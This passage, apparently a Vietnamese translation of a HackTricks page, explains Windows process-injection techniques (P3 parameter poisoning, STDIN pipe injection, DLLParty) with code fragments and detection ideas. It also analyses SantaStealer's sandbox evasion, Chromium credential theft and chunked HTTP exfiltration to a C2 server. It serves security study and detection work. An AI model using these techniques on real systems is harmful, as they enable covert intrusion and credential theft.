- Các implant lớn thường cần chuyển cách nhúng shellcode từ chuỗi literal sang **mảng byte/khởi tạo bằng dấu ngoặc nhọn** để biểu diễn chính xác toàn bộ bộ đệm trong mã nguồn injector.

Ý tưởng phát hiện
- Ghi từ xa vào **các trang thực thi được hỗ trợ bởi ảnh** (`MEM_IMAGE`, `PAGE_EXECUTE*`) thay vì các vùng cấp phát riêng tư RWX/RX phổ biến hơn.
- Các điểm vào hàm xuất có byte trong bộ nhớ không còn khớp với tệp nền trên đĩa.
- Luồng từ xa hoặc các chuyển hướng ngữ cảnh bắt đầu thực thi bên trong một hàm xuất DLL hợp lệ mà những byte đầu tiên vừa bị sửa đổi.
- Các chuỗi `VirtualProtect(Ex)` / `WriteProcessMemory` đáng ngờ nhắm vào các trang `.text` của DLL, sau đó là tạo luồng.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Đầu độc tham số tiến trình (P3)

Đầu độc tham số tiến trình (P3) là một kỹ thuật **tiêm mã vào tiến trình / né tránh EDR** , tránh đường ghi từ xa kinh điển (`VirtualAllocEx` + `WriteProcessMemory`). Thay vì sao chép byte vào một tiến trình đích đang chạy, kỹ thuật này lợi dụng việc Windows **sao chép các tham số khởi động `CreateProcessW` được chọn vào tiến trình con** và lưu chúng bên trong `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Các vùng mang dữ liệu có thể đầu độc được sao chép bởi `CreateProcessW`

Các vùng mang dữ liệu hữu ích gồm:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (kèm `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Các giới hạn thực tế của vùng mang dữ liệu:

- `lpCommandLine` phải trỏ đến **bộ nhớ có thể ghi** đối với `CreateProcessW`, và bị giới hạn ở **32.767 ký tự Unicode** , tính cả ký tự kết thúc null.
- `lpEnvironment` phải là một khối môi trường Unicode gồm các chuỗi `NAME=VALUE\0` liên tiếp, kết thúc bằng một `\0` bổ sung.
- `lpReserved` được dành riêng chính thức, vì vậy ánh xạ `ShellInfo` nên được xem là chi tiết triển khai chứ không phải một giao ước ổn định được tài liệu hóa.

Điều này biến quá trình tạo tiến trình thông thường thành **cơ chế truyền tải payload**. Người vận hành tạo tiến trình con với dữ liệu khởi động do kẻ tấn công kiểm soát và để Windows thực hiện thao tác sao chép liên tiến trình.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Luồng tra cứu từ xa không dùng API ghi từ xa

Sau khi tiến trình con được tạo, xác định vị trí bộ đệm đã sao chép bằng các primitive **chỉ đọc** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → lấy `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Đọc `PEB` từ xa
3. Theo con trỏ `PEB.ProcessParameters`
4. Đọc `RTL_USER_PROCESS_PARAMETERS`
5. Dùng con trỏ đã chọn:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Luồng tối giản:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Thực thi bộ đệm tham số đã sao chép

Vùng tham số đã sao chép thường có quyền `RW`, không có quyền thực thi. Chuỗi P3 phổ biến là:

1. Tạo tiến trình theo cách thông thường (không tạm dừng)
2. Đặt trang tham số đã chọn thành có quyền thực thi bằng `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Tái sử dụng handle luồng chính đã được trả về trong `PROCESS_INFORMATION`
4. Chuyển hướng thực thi bằng `NtSetContextThread` (`CONTEXT_CONTROL`, ghi đè `RIP`)

Không giống các quy trình chiếm quyền luồng cổ điển, cách này **không yêu cầu** `SuspendThread` / `ResumeThread`; có thể thay đổi ngữ cảnh trực tiếp trên handle luồng chính được trả về.

Cách này tránh một số API thường được giám sát để phát hiện việc tiêm mã:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- thường còn có cả `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Giới hạn byte null và shellcode theo giai đoạn

Cả ba vật mang đều là **dữ liệu chuỗi hoặc dạng chuỗi**, vì vậy payload thô chứa `0x00` sẽ bị cắt cụt trong quá trình truyền. Một cách khắc phục thực tế là dùng **giai đoạn đầu không có byte null** , tái tạo các hằng số trong lúc chạy rồi nạp một giai đoạn thứ hai bất kỳ.

Một mẫu đơn giản là tổng hợp hằng số dựa trên XOR:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Nhờ đó, giai đoạn đầu có thể tạo các chuỗi trên stack, đối số API, đường dẫn DLL hoặc trình nạp shellcode giai đoạn hai mà không nhúng byte null vào tham số được truyền.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Các lệnh gọi API dựa trên stack từ giai đoạn đầu

Khi giai đoạn đầu tiên cần gọi các API như `LoadLibraryA`, nó có thể:

- đẩy chuỗi/bộ đệm lên ngăn xếp của tiến trình đích
- dành chỗ cho **vùng shadow 32 byte trên x64**
- đặt `RCX`, `RDX`, `R8`, `R9` thành các hằng số hoặc con trỏ tương đối với `RSP`
- giữ `RSP` **căn chỉnh theo biên 16 byte** trước khi gọi

Sau đó, có thể sao chép giai đoạn thứ hai từ ngăn xếp vào vùng cấp phát `PAGE_READWRITE`, chuyển quyền bảo vệ thành `PAGE_EXECUTE_READ` bằng `VirtualProtect` rồi nhảy đến đó, tránh cấp phát trực tiếp vùng RWX.

### <span class="translation-source-anchor" id="detection-ideas"></span>Ý tưởng phát hiện

Các cơ hội phát hiện hữu ích được các tác giả đề cập:

- `VirtualProtectEx` / `NtProtectVirtualMemory` khiến **các trang tham số tiến trình có quyền thực thi**
- thay đổi quyền bảo vệ đó rồi gọi `SetThreadContext` / `NtSetContextThread`
- đọc từ xa `PEB`, sau đó là `RTL_USER_PROCESS_PARAMETERS`
- các giá trị `lpCommandLine`, `lpEnvironment` hoặc `STARTUPINFO.lpReserved` dài bất thường / có entropy cao trong lúc tạo tiến trình

### <span class="translation-source-anchor" id="notes"></span>Ghi chú

- P3 là một **mánh chuyển dữ liệu giữa các tiến trình**, chứ bản thân nó không phải là một cơ chế thực thi hoàn chỉnh: tham số được sao chép vẫn cần được đổi quyền sang thực thi và cần một phương thức chuyển hướng thực thi.
- Các tác giả đã cân nhắc `RtlCreateProcessReflection` / Dirty Vanity nhưng loại bỏ vì bên trong nó gọi đến các primitive đáng ngờ như `NtWriteVirtualMemory` và `NtCreateThreadEx`.

Để chuyển payload vào một tiến trình Windows **đang tồn tại** thông qua mô tả luồng, rồi chiếm quyền điều khiển địa chỉ trả về của luồng đang chờ, xem [Đặt tên luồng để gọi và chiếm quyền điều khiển luồng đang chờ](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Tiêm qua pipe STDIN của console

Một tiến trình con console tương tác cũng có thể được dùng làm **cơ chế chuyển payload**. Công cụ tiêm chuyển hướng đầu vào chuẩn của tiến trình con sang một pipe rồi gửi một dấu đánh dấu theo sau là shellcode. Sau khi chương trình console đọc dữ liệu vào bộ nhớ riêng của chính nó, công cụ tiêm tìm bộ đệm đó, cấp quyền thực thi cho nó rồi chuyển hướng một luồng con đến đó. Cách này tránh dùng `VirtualAllocEx` và `WriteProcessMemory`, nhưng đây vẫn là tiêm tiến trình chứ không phải một phương thức né tránh EDR nói chung.<sup>[[41]](#references)</sup>

Mặc dù được mô tả là “named pipe”, bản triển khai tham chiếu gọi `CreatePipe`, hàm này tạo ra một **pipe ẩn danh**. Windows triển khai pipe ẩn danh bằng các đối tượng pipe có tên duy nhất ở bên trong, nhưng PoC không chọn đường dẫn `\\.\pipe\<name>` cũng không gọi `CreateNamedPipe`. Nó tạo các handle có thể kế thừa bằng bộ mô tả bảo mật mặc định, đặt handle đọc vào `STARTUPINFO.hStdInput`, bật `STARTF_USESTDHANDLES` và khởi chạy một tiến trình con mới với tính năng kế thừa handle được bật. Do đó, PoC này khởi chạy tệp thực thi console được cung cấp; nó không gắn pipe vào một tiến trình hiện có.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Quy trình tham khảo

Phần triển khai sử dụng chuỗi bước sau:<sup>[[41]](#references)</sup>

1. Tạo các cặp pipe ẩn danh cho `STDIN` và `STDOUT` của tiến trình con. Tắt tính kế thừa trên hai handle phía tiến trình cha và đóng các bản sao phía tiến trình con trong tiến trình cha sau khi tạo tiến trình.
2. Khởi chạy một tệp thực thi tương tác như `netsh.exe` hoặc `nslookup.exe` với `CREATE_NEW_CONSOLE`. Tiến trình con kế thừa các handle chuẩn đã được chuyển hướng.
3. Gửi toàn bộ mảng nhị phân `rawData` bằng `WriteFile` qua handle `STDIN` phía tiến trình cha. Chương trình console tiếp nhận các byte và lưu một bản sao trong một vùng đã cấp phát riêng tư của nó.
4. Duyệt không gian địa chỉ của tiến trình con bằng `VirtualQueryEx`, đọc các vùng `MEM_PRIVATE` khả nghi bằng `ReadProcessMemory`, rồi tìm dấu đánh dấu ở đầu `rawData`.
5. Đổi quyền của bộ đệm được tìm thấy thành `PAGE_EXECUTE_READWRITE` bằng `VirtualProtectEx`.
6. Xác định luồng chính, tạm dừng luồng đó, đặt `RIP` thành `found_address + 0x19` bằng `NtSetContextThread`, rồi tiếp tục luồng.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

Phần triển khai được cung cấp chỉ dành cho x64: nó sửa đổi `CONTEXT.Rip` và payload nhúng là shellcode x64. `rawData` bắt đầu bằng dấu đánh dấu dài 25 byte, vì vậy các byte thực thi bắt đầu tại độ lệch thập lục phân `0x19`. Khi thay payload, hãy giữ nguyên bố cục đó hoặc cập nhật đồng bộ dấu đánh dấu, véc-tơ tìm kiếm, kích thước mảng và độ lệch thực thi. Các chú thích trong mã nguồn cũng liệt kê `0x0A`, `0x0D` và `0x1A` là các ký tự không hợp lệ. Quy trình này không thay đổi token hoặc đặc quyền của tiến trình con.<sup>[[41]](#references)</sup>

Để xem các trình trợ giúp native nhỏ và mẫu biên dịch payload, hãy xem [Payload C trên Windows](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Tiêm DLL bằng callback thread-pool, không dùng shellcode (DLLParty)

DLLParty điều chỉnh kiểu tiêm thread-pool của PoolParty để khiến một worker hiện có của tiến trình đích gọi `LoadLibraryA`, thay vì thực thi một stub callback được tiêm vào. Cơ chế điều phối của nó là một completion `TP_DIRECT` được đưa vào cổng hoàn tất I/O của pool đích. Cách này không vượt qua quyền của tiến trình: PoC gọi `OpenProcess(PROCESS_ALL_ACCESS)` và cần bộ nhớ đích có thể đọc/ghi cùng các handle worker-factory và cổng hoàn tất có thể sao chép.<sup>[[46]](#references)[[47]](#references)</sup>

Trên Windows x64, worker truyền một con trỏ đến `TP_CALLBACK_INSTANCE` nằm trên ngăn xếp vào `RCX`, đối số callback đầu tiên. `LoadLibraryA` diễn giải cùng con trỏ đó dưới dạng `LPCSTR`. Trong đường thực thi đã thử nghiệm, `TppWorkerThread` tạo con trỏ tại `RSP+0x178`, trong khi lệnh ghi thông thường đầu tiên của nó vào đối tượng đó nằm tại `RSP+0x1d0`. Do đó, một đường dẫn DLL kết thúc bằng null và vừa trong tiền tố 0x58 byte này có thể nằm ở đầu instance mà không bị ghi đè trước khi điều phối. Đây là quan sát riêng cho một bản dựng cụ thể, không phải bảo đảm ABI được Windows tài liệu hóa.<sup>[[46]](#references)[[47]](#references)</sup>

Quy trình tham khảo như sau:<sup>[[46]](#references)[[47]](#references)</sup>

1. Liệt kê các handle của tiến trình đích bằng `NtQuerySystemInformation(SystemHandleInformation)` và xác định `TpWorkerFactory` bằng cách truy vấn loại đối tượng. Sao chép một handle worker-factory rồi truy vấn `WorkerFactoryBasicInformation`; `StartParameter` cung cấp `TP_POOL` từ xa. Bỏ qua các factory có `TotalWorkerCount == 0`.
2. Đọc `TP_POOL.CompletionPort` và duyệt danh sách worker riêng của pool. Trên bản dựng Windows 10 19045 x64 đã kiểm thử (`ntdll.dll 10.0.19041.4842`), đầu danh sách nằm tại `pool+0x60`; mỗi liên kết nằm tại `worker+0x10`, do đó slot callback-instance tại `worker+0x38` bằng `link+0x28`. PoC kiểm tra căn chỉnh con trỏ, tính đối ứng của liên kết, quyền sở hữu pool, ID luồng khác 0, các nút lặp lại và đầu danh sách ổn định.
3. Ghi đường dẫn DLL vào **mọi** slot worker tìm được vì bất kỳ worker nào cũng có thể nhận completion đã xếp hàng. Đặt một `TP_DIRECT` có `Callback = LoadLibraryA` trong bộ nhớ đích có thể ghi. PoC dùng `last_slot-0x500` trên stack của worker thay vì `VirtualAllocEx`; độ lệch này mang tính thử nghiệm và không được chồng lấn với dữ liệu stack đang hoạt động.
4. Sao chép handle completion-port của tiến trình đích rồi gọi `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. Địa chỉ `TP_DIRECT` ở tiến trình đích là khóa completion. Sau đó, một worker hiện có gọi `LoadLibraryA` bằng con trỏ callback-instance đã bị ghi đè, nạp một DLL mà tiến trình đích có thể truy cập.

PoC nhận PID tiến trình đích (`DLLParty.exe <target_pid>`) và dùng đường dẫn DLL được mã hóa cứng trong `DLLParty.cpp`; hãy đặt đường dẫn mà tiến trình đích có thể truy cập trước khi biên dịch tệp thực thi x64. Nó cũng dùng địa chỉ `LoadLibraryA` trong tiến trình của chính nó làm callback từ xa, nên giả định địa chỉ đó hợp lệ trong tiến trình đích. Mã không kiểm tra độ dài đường dẫn so với tiền tố 0x58 byte, cũng không kiểm tra việc duyệt worker có tìm thấy slot nào trước khi truy cập phần tử cuối hay không. Xác minh lại các độ lệch riêng, bố cục stack và vùng nhớ có thể ghi phù hợp với bản dựng đích. Việc bỏ `CreateRemoteThreadEx`, shellcode và `VirtualAllocEx` không loại bỏ thao tác ghi xuyên tiến trình hay telemetry về việc nạp DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Kỹ thuật của SantaStealer nhằm né tránh không dùng tệp và đánh cắp thông tin xác thực

SantaStealer (còn gọi là BluelineStealer) cho thấy các trình đánh cắp thông tin hiện đại kết hợp né tránh phần mềm diệt virus, chống phân tích và truy cập thông tin xác thực trong cùng một quy trình.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Lọc theo bố cục bàn phím và trì hoãn trong sandbox

- Một cờ cấu hình (`anti_cis`) liệt kê các bố cục bàn phím đã cài đặt bằng `GetKeyboardLayoutList`. Nếu phát hiện bố cục chữ Kirin, mẫu mã độc tạo một dấu hiệu `CIS` rỗng rồi chấm dứt trước khi chạy các mô-đun đánh cắp, đảm bảo nó không bao giờ kích hoạt ở các khu vực bị loại trừ, đồng thời để lại dấu vết phục vụ săn tìm.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Logic `check_antivm` nhiều lớp

- Biến thể A duyệt danh sách tiến trình, băm tên từng tiến trình bằng checksum cuộn tùy chỉnh rồi so sánh với danh sách chặn nhúng sẵn dành cho trình gỡ lỗi/sandbox; nó cũng tính lại checksum trên tên máy tính và kiểm tra các thư mục làm việc như `C:\analysis`.
- Biến thể B kiểm tra các thuộc tính hệ thống (ngưỡng tối thiểu số lượng tiến trình, thời gian hoạt động gần đây), gọi `OpenServiceA("VBoxGuest")` để phát hiện các tiện ích bổ sung của VirtualBox và kiểm tra thời gian quanh các lần ngủ để phát hiện thao tác chạy từng bước. Chỉ cần phát hiện bất kỳ dấu hiệu nào, nó sẽ hủy trước khi khởi chạy các mô-đun.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Trình trợ giúp không dùng tệp + nạp phản chiếu ChaCha20 hai lớp

- DLL/EXE chính nhúng một trình trợ giúp thông tin xác thực Chromium, được ghi ra đĩa hoặc ánh xạ thủ công vào bộ nhớ; ở chế độ không dùng tệp, nó tự phân giải các import/relocation nên không ghi ra bất kỳ tệp trợ giúp nào.
- Trình trợ giúp đó lưu một DLL giai đoạn hai được mã hóa hai lần bằng ChaCha20 (hai khóa 32 byte + hai nonce 12 byte). Sau cả hai lượt, nó nạp phản chiếu blob (không dùng `LoadLibrary`) và gọi các hàm export `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup` có nguồn gốc từ [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Các routine ChromElevator dùng kỹ thuật làm rỗng tiến trình phản chiếu bằng direct syscall để tiêm mã vào trình duyệt Chromium đang chạy, kế thừa khóa AppBound Encryption và giải mã mật khẩu/cookie/thẻ tín dụng trực tiếp từ cơ sở dữ liệu SQLite bất chấp các biện pháp tăng cường bảo vệ ABE.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Thu thập dữ liệu trong bộ nhớ theo mô-đun và trích xuất qua HTTP theo từng khối

- `create_memory_based_log` lặp qua bảng con trỏ hàm toàn cục `memory_generators` và tạo một luồng cho mỗi mô-đun được bật (Telegram, Discord, Steam, ảnh chụp màn hình, tài liệu, tiện ích mở rộng trình duyệt, v.v.). Mỗi luồng ghi kết quả vào các bộ đệm dùng chung và báo số lượng tệp sau khoảng 45 giây chờ các luồng kết thúc.
- Sau khi hoàn tất, mọi thứ được nén bằng thư viện `miniz` liên kết tĩnh thành `%TEMP%\\Log.zip`. Sau đó, `ThreadPayload1` ngủ 15 giây và truyền kho lưu trữ theo các khối 10 MB qua HTTP POST đến `http://<C2>:6767/upload`, giả mạo ranh giới `multipart/form-data` của trình duyệt (`----WebKitFormBoundary***`). Mỗi khối bổ sung `User-Agent: upload`, `auth: <build_id>`, `w: <campaign_tag>` tùy chọn, và khối cuối cùng thêm `complete: true` để máy chủ C2 biết việc ghép lại đã hoàn tất.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Chiến thuật né tránh nâng cao: chiếm dụng chính xác mô-đun](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – nhật ký](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Ngăn xếp lời gọi: không còn đường miễn phí cho phần mềm độc hại](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – tài liệu](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – ví dụ](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – ví dụ](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – giả mạo ngăn xếp lời gọi PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Chuỗi lây nhiễm mới và kỹ thuật làm rối dựa trên ConfuserEx của DarkCloud Stealer](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Có nên tin vào zero trust? Vượt qua kiểm tra trạng thái thiết bị của Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Trước ToolShell: Khám phá các chiến dịch ransomware trước đây của Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: Lạm dụng các export được chuyển tiếp](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Danh mục Forwarded Exports của Windows 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Thứ tự tìm kiếm thư viện liên kết động](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Bảo mật quy trình và quyền truy cập](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – Tài liệu tham khảo EKU (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Trình giám sát tiến trình](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [Trình khởi chạy CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – Đối phó với EDR nhờ sự bảo vệ của Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Phá vỡ lớp bảo vệ của Windows Defender bằng kỹ thuật chuyển hướng thư mục](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – tài liệu tham khảo lệnh mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Sau bức màn thuần khiết: Từ RAT đến trình dựng rồi đến lập trình viên](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer sắp đến thị trấn: Một mã đánh cắp thông tin mới đầy tham vọng](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Giải mã mã hóa App-Bound của Chrome](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: Vô hiệu hóa phần mềm độc hại Node.js bằng cách truy vết API](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Người đẹp ngủ trong rừng: Đưa Adaptix vào giấc ngủ bằng Crystal Palace](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – Đầu độc tham số tiến trình](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Cyberdefense – bộ nạp p3](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Người đẹp ngủ trong rừng II: CFG, CET và giả mạo ngăn xếp](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ngụy trang trạng thái ngủ của Ekko](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Ẩn ETW của Dotnet](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - Lạm dụng Chrome Remote Desktop trong hoạt động Red Team: Hướng dẫn thực tế](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR được cải tiến: Biến trình điều khiển khắc phục sự cố của Defender thành một nguyên thủy thao tác kernel](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Kết xuất-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Mã đồng hành Function Peekaboo của MDSec](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: Tạo các hàm tự che giấu bằng LLVM](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Tài liệu Microsoft - VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - mã nguồn InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - hàm CreatePipe](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - Tạo tiến trình con với đầu vào và đầu ra được chuyển hướng](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: Tái tạo công cụ C# bằng WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - Biên dịch dự án C# / .NET](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [Bằng chứng khái niệm và mã nguồn DLLParty](https://github.com/epersic/DLLParty)
- [47] [DLLParty — Lạm dụng các thành phần nội bộ của nhóm luồng để chèn DLL không cần shellcode](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [Bộ dữ liệu chuẩn EMBER2024 và bộ công cụ thrember](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Sử dụng EMBER2024 để đánh giá các implant của đội đỏ](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – Né tránh các phương thức phát hiện dựa trên học máy](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – Khung tải .NET dựa trên XAML NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – Kiểu liệt kê AMSI_RESULT](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – Phương thức IAntimalware::Scan](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - Phân tích kỹ thuật 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Tổng quan về tprtdll-Injection và danh mục hàm xuất](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [PoC tự tiêm Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [PoC tiêm vào tiến trình khác của Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Bài nghiên cứu về kỹ thuật lén đưa ScriptBlock](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [PoC PowerShell về kỹ thuật ScriptBlock Smuggling của BC-SECURITY](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [Bài viết phân tích kỹ thuật ScriptBlock Smuggling của iPurple](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
